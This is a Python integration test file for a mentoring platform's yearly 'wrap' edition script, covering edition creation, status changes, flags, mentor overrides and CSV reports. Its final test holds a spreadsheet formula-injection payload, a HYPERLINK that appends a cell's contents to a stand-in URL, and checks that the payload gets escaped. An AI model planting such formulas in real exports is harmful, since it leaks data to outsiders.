"""`scripts/wrap_edition.py` against the database (decision 379)."""

from __future__ import annotations

import datetime as dt
import random
import uuid
from collections.abc import AsyncIterator, Sequence
from typing import Any

import pytest
import pytest_asyncio
from scripts import wrap_edition as script
from sqlalchemy import text
from sqlalchemy.ext.asyncio import AsyncEngine
from tests.integration.factories import add_session

from app.infra.etl.cli import EXIT_OK, EXIT_REFUSED
from conftest import add_user

pytestmark = [pytest.mark.db, pytest.mark.asyncio]

NOW = dt.datetime(2026, 12, 18, 9, 0, tzinfo=dt.UTC)


async def call(engine: AsyncEngine, *argv: str, now: dt.datetime = NOW) -> int:
    return await script.run(engine, script.parser().parse_args(argv), now=now)


async def edition_row(engine: AsyncEngine, key: str) -> dict[str, Any] | None:
    async with engine.connect() as conn:
        row = (
            (await conn.execute(text("SELECT * FROM wrap_editions WHERE key = :k"), {"k": key}))
            .mappings()
            .first()
        )
    return dict(row) if row else None


class Fresh:
    """A key and a year no other edition uses; the edition is deleted after."""

    def __init__(self, key: str, year: int) -> None:
        self.key, self.year = key, year

    def create(self, *extra: str) -> Sequence[str]:
        return (
            "create", "--key", self.key, "--kind", "platform", "--year", str(self.year),
            "--audience", "approved_mentor", "--design", "v2", *extra,
        )  # fmt: skip


@pytest_asyncio.fixture
async def fresh(db_engine: AsyncEngine) -> AsyncIterator[Fresh]:
    async with db_engine.connect() as conn:
        used = set(
            (await conn.execute(text("SELECT year FROM wrap_editions WHERE kind = 'platform'")))
            .scalars()
            .all()
        )
    year = random.choice([y for y in range(2021, 2101) if y not in used])  # noqa: S311
    made = Fresh(f"t_{uuid.uuid4().hex[:12]}", year)
    yield made
    async with db_engine.begin() as conn:
        await conn.execute(text("DELETE FROM wrap_editions WHERE key = :k"), {"k": made.key})


async def created(engine: AsyncEngine, fresh: Fresh) -> dict[str, Any]:
    assert await call(engine, *fresh.create()) == EXIT_OK
    row = await edition_row(engine, fresh.key)
    assert row is not None
    return row


# --------------------------------------------------------------------------
# create
# --------------------------------------------------------------------------


async def test_create_makes_a_draft_over_the_calendar_year(
    db_engine: AsyncEngine, fresh: Fresh
) -> None:
    row = await created(db_engine, fresh)

    assert row["status"] == "draft"
    assert row["kind"] == "platform"
    assert row["audience_rule"] == "approved_mentor"
    assert row["window_start"] == dt.datetime(fresh.year, 1, 1, tzinfo=dt.UTC)
    assert row["window_end"] == dt.datetime(fresh.year + 1, 1, 1, tzinfo=dt.UTC)
    assert row["flags"] == {} and row["content"] == {} and row["live_at"] is None


async def test_create_takes_a_window(db_engine: AsyncEngine, fresh: Fresh) -> None:
    code = await call(
        db_engine, *fresh.create("--window-start", f"{fresh.year}-02-01", "--window-end",
                                 f"{fresh.year}-12-01"),
    )  # fmt: skip

    assert code == EXIT_OK
    row = await edition_row(db_engine, fresh.key)
    assert row is not None
    assert row["window_start"] == dt.datetime(fresh.year, 2, 1, tzinfo=dt.UTC)


async def test_create_refuses_a_taken_key_or_kind_and_year(
    db_engine: AsyncEngine, fresh: Fresh, capsys: pytest.CaptureFixture[str]
) -> None:
    await created(db_engine, fresh)

    same_year = Fresh(f"{fresh.key}_b", fresh.year)
    assert await call(db_engine, *same_year.create()) == EXIT_REFUSED
    assert "refused" in capsys.readouterr().out
    assert await edition_row(db_engine, same_year.key) is None


async def test_create_refuses_an_empty_window(db_engine: AsyncEngine, fresh: Fresh) -> None:
    code = await call(
        db_engine, *fresh.create("--window-start", f"{fresh.year}-06-01", "--window-end",
                                 f"{fresh.year}-06-01"),
    )  # fmt: skip

    assert code == EXIT_REFUSED
    assert await edition_row(db_engine, fresh.key) is None


# --------------------------------------------------------------------------
# status
# --------------------------------------------------------------------------


async def test_status_prints_the_edition_and_its_switches(
    db_engine: AsyncEngine, fresh: Fresh, capsys: pytest.CaptureFixture[str]
) -> None:
    await created(db_engine, fresh)
    capsys.readouterr()

    assert await call(db_engine, "status", "--edition", fresh.key) == EXIT_OK

    out = capsys.readouterr().out
    assert f"edition        {fresh.key}" in out
    assert "status         draft" in out
    assert "entry_banner          off" in out
    assert "quizzes               on" in out
    assert "slide_seconds         6" in out


async def test_going_live_records_the_time_once(db_engine: AsyncEngine, fresh: Fresh) -> None:
    await created(db_engine, fresh)
    later = NOW + dt.timedelta(days=3)

    for target, now in (("preview", NOW), ("live", NOW), ("archived", later)):
        assert await call(db_engine, "status", "--edition", fresh.key, "--to", target, now=now) == 0

    row = await edition_row(db_engine, fresh.key)
    assert row is not None
    assert row["status"] == "archived"
    assert row["live_at"] == NOW


async def test_a_move_the_plan_does_not_allow_writes_nothing(
    db_engine: AsyncEngine, fresh: Fresh
) -> None:
    await created(db_engine, fresh)

    assert await call(db_engine, "status", "--edition", fresh.key, "--to", "live") == EXIT_REFUSED

    row = await edition_row(db_engine, fresh.key)
    assert row is not None
    assert row["status"] == "draft" and row["live_at"] is None


async def test_an_unknown_edition_is_refused(db_engine: AsyncEngine) -> None:
    assert await call(db_engine, "status", "--edition", "no_such_edition") == EXIT_REFUSED
    assert await call(db_engine, "set-flag", "--edition", "no_such_edition", "quizzes=off") == 1


# --------------------------------------------------------------------------
# set-flag
# --------------------------------------------------------------------------


async def test_set_flag_stores_only_what_changed_and_keeps_earlier_switches(
    db_engine: AsyncEngine, fresh: Fresh
) -> None:
    await created(db_engine, fresh)

    assert await call(db_engine, "set-flag", "--edition", fresh.key, "quizzes=off") == EXIT_OK
    assert (
        await call(
            db_engine, "set-flag", "--edition", fresh.key, "slide_seconds=8", "scenes.rating=off"
        )
        == EXIT_OK
    )

    row = await edition_row(db_engine, fresh.key)
    assert row is not None
    assert row["flags"] == {
        "quizzes": False,
        "slide_seconds": 8,
        "scenes": {"rating": {"enabled": False}},
    }


# --------------------------------------------------------------------------
# override
# --------------------------------------------------------------------------


async def overrides(engine: AsyncEngine, mentor: uuid.UUID) -> dict[str, Any] | None:
    async with engine.connect() as conn:
        row = (
            (
                await conn.execute(
                    text("SELECT * FROM mentor_wrap_overrides WHERE mentor_id = :m"), {"m": mentor}
                )
            )
            .mappings()
            .first()
        )
    return dict(row) if row else None


async def test_override_hides_shows_and_excludes_keeping_what_is_not_given(
    db_engine: AsyncEngine, fresh: Fresh
) -> None:
    await created(db_engine, fresh)
    async with db_engine.begin() as conn:
        mentor = await add_user(conn, f"wrap-{uuid.uuid4()}@example.test", primary_role="mentor")
    base = ("override", "--edition", fresh.key, "--mentor", str(mentor))

    assert (
        await call(db_engine, *base, "--hide", "rating", "--hide", "quiz_1", "--note", "asked") == 0
    )
    assert await call(db_engine, *base, "--exclude") == EXIT_OK
    # Showing a scene keeps the exclusion and the note it was not given.
    assert await call(db_engine, *base, "--show", "quiz_1") == EXIT_OK

    row = await overrides(db_engine, mentor)
    assert row is not None
    assert row["hide_scenes"] == ["rating"]
    assert row["excluded"] is True
    assert row["note"] == "asked"

    assert await call(db_engine, *base, "--include") == EXIT_OK
    row = await overrides(db_engine, mentor)
    assert row is not None
    assert row["excluded"] is False and row["hide_scenes"] == ["rating"]


async def test_override_refuses_a_scene_hidden_and_shown_at_once(
    db_engine: AsyncEngine, fresh: Fresh
) -> None:
    await created(db_engine, fresh)
    async with db_engine.begin() as conn:
        mentor = await add_user(conn, f"wrap-{uuid.uuid4()}@example.test", primary_role="mentor")

    code = await call(
        db_engine, "override", "--edition", fresh.key, "--mentor", str(mentor),
        "--hide", "rating", "--show", "rating",
    )  # fmt: skip

    assert code == EXIT_REFUSED
    assert await overrides(db_engine, mentor) is None


async def test_override_refuses_an_unknown_mentor(db_engine: AsyncEngine, fresh: Fresh) -> None:
    await created(db_engine, fresh)
    nobody = uuid.uuid4()

    code = await call(db_engine, "override", "--edition", fresh.key, "--mentor", str(nobody))

    assert code == EXIT_REFUSED
    assert await overrides(db_engine, nobody) is None


# --------------------------------------------------------------------------
# report
# --------------------------------------------------------------------------


@pytest_asyncio.fixture
async def letter(db_engine: AsyncEngine) -> AsyncIterator[str]:
    """A mentor letter edition over March 2019, which no other fixture writes
    sessions into; deleted after."""
    async with db_engine.connect() as conn:
        used = set(
            (
                await conn.execute(
                    text("SELECT year FROM wrap_editions WHERE kind = 'mentor_letter'")
                )
            )
            .scalars()
            .all()
        )
    year = random.choice([y for y in range(2021, 2101) if y not in used])  # noqa: S311
    key = f"t_{uuid.uuid4().hex[:12]}"
    created = await call(
        db_engine,
        "create", "--key", key, "--kind", "mentor_letter", "--year", str(year),
        "--audience", "held_session", "--design", "v2",
        "--window-start", "2019-03-01", "--window-end", "2019-04-01",
    )  # fmt: skip
    assert created == EXIT_OK
    yield key
    async with db_engine.begin() as conn:
        await conn.execute(text("DELETE FROM wrap_editions WHERE key = :k"), {"k": key})


async def held_in_march(
    engine: AsyncEngine, *, reviewed: str | None = None
) -> tuple[uuid.UUID, str]:
    """A mentor with one session held in March 2019, its mentee named
    something the report must never print; with ``reviewed``, the mentee's
    published review of them."""
    mentee_name = f"Zeb{uuid.uuid4().hex[:6]}"
    async with engine.begin() as conn:
        mentor = await add_user(
            conn, f"wrap-report-{uuid.uuid4()}@example.test", first_name="Goodness",
            primary_role="mentor", timezone="Africa/Lagos",
        )  # fmt: skip
        mentee = await add_user(
            conn, f"wrap-report-{uuid.uuid4()}@example.test", first_name=mentee_name
        )
    await add_session(
        engine, mentor, mentee=mentee, minutes=60,
        starts_at=dt.datetime(2019, 3, 6, 10, tzinfo=dt.UTC),
    )  # fmt: skip
    if reviewed is not None:
        async with engine.begin() as conn:
            await conn.execute(
                text(
                    "INSERT INTO reviews (reviewed_by, reviewed_for, communication_rating, "
                    "knowledge_rating, practicality_rating, support_rating, valuable_rating, "
                    "overall_rating, nps_recommend_score, public_review, created_at) "
                    "VALUES (:by, :for_, 3, 3, 3, 3, 3, 5, 9, :w, :at)"
                ),
                {
                    "by": mentee,
                    "for_": mentor,
                    "w": reviewed,
                    "at": dt.datetime(2019, 3, 20, tzinfo=dt.UTC),
                },
            )
    return mentor, mentee_name


async def test_report_lists_each_letter_mentor_marking_an_exclusion(
    db_engine: AsyncEngine, letter: str, capsys: pytest.CaptureFixture[str]
) -> None:
    kept, kept_mentee = await held_in_march(db_engine)
    dropped, _ = await held_in_march(db_engine)
    assert await call(
        db_engine, "override", "--edition", letter, "--mentor", str(dropped),
        "--exclude", "--hide", "rating",
    ) == EXIT_OK  # fmt: skip
    capsys.readouterr()

    assert await call(db_engine, "report", "--edition", letter) == EXIT_OK

    lines = capsys.readouterr().out.splitlines()
    assert lines[0].startswith("mentor_id,first_name,handle,excluded,hidden_scenes,time_zone")
    rows = {line.split(",")[0]: line.split(",") for line in lines[1:]}
    assert set(rows) == {str(kept), str(dropped)}
    assert rows[str(kept)][3:9] == ["off", "", "Africa/Lagos", "1", "60", "1"]
    assert rows[str(dropped)][3:5] == ["on", "rating"]
    assert kept_mentee not in "\n".join(lines)


async def test_report_quotes_lists_reviews_the_pm_may_quote_without_the_reviewer(
    db_engine: AsyncEngine, letter: str, capsys: pytest.CaptureFixture[str]
) -> None:
    words = "Goodness walked me through every line of my statement of purpose."
    mentor, mentee_name = await held_in_march(db_engine, reviewed=words)
    capsys.readouterr()

    assert await call(db_engine, "report", "--edition", letter, "--quotes") == EXIT_OK

    out = capsys.readouterr().out
    assert out.splitlines()[0] == "mentor_id,first_name,review_id,recommend_score,written,text"
    assert f"{mentor},Goodness," in out and words in out
    assert mentee_name not in out


async def test_report_refuses_an_edition_that_is_not_a_mentor_letter(
    db_engine: AsyncEngine, fresh: Fresh
) -> None:
    await created(db_engine, fresh)

    assert await call(db_engine, "report", "--edition", fresh.key) == EXIT_REFUSED


async def test_report_quotes_cannot_run_as_a_spreadsheet_formula(
    db_engine: AsyncEngine, letter: str, capsys: pytest.CaptureFixture[str]
) -> None:
    words = '=HYPERLINK("http://example.test/?"&A2,"Goodness was wonderful, truly the best")'
    await held_in_march(db_engine, reviewed=words)
    capsys.readouterr()

    assert await call(db_engine, "report", "--edition", letter, "--quotes") == EXIT_OK

    assert "'=HYPERLINK(" in capsys.readouterr().out
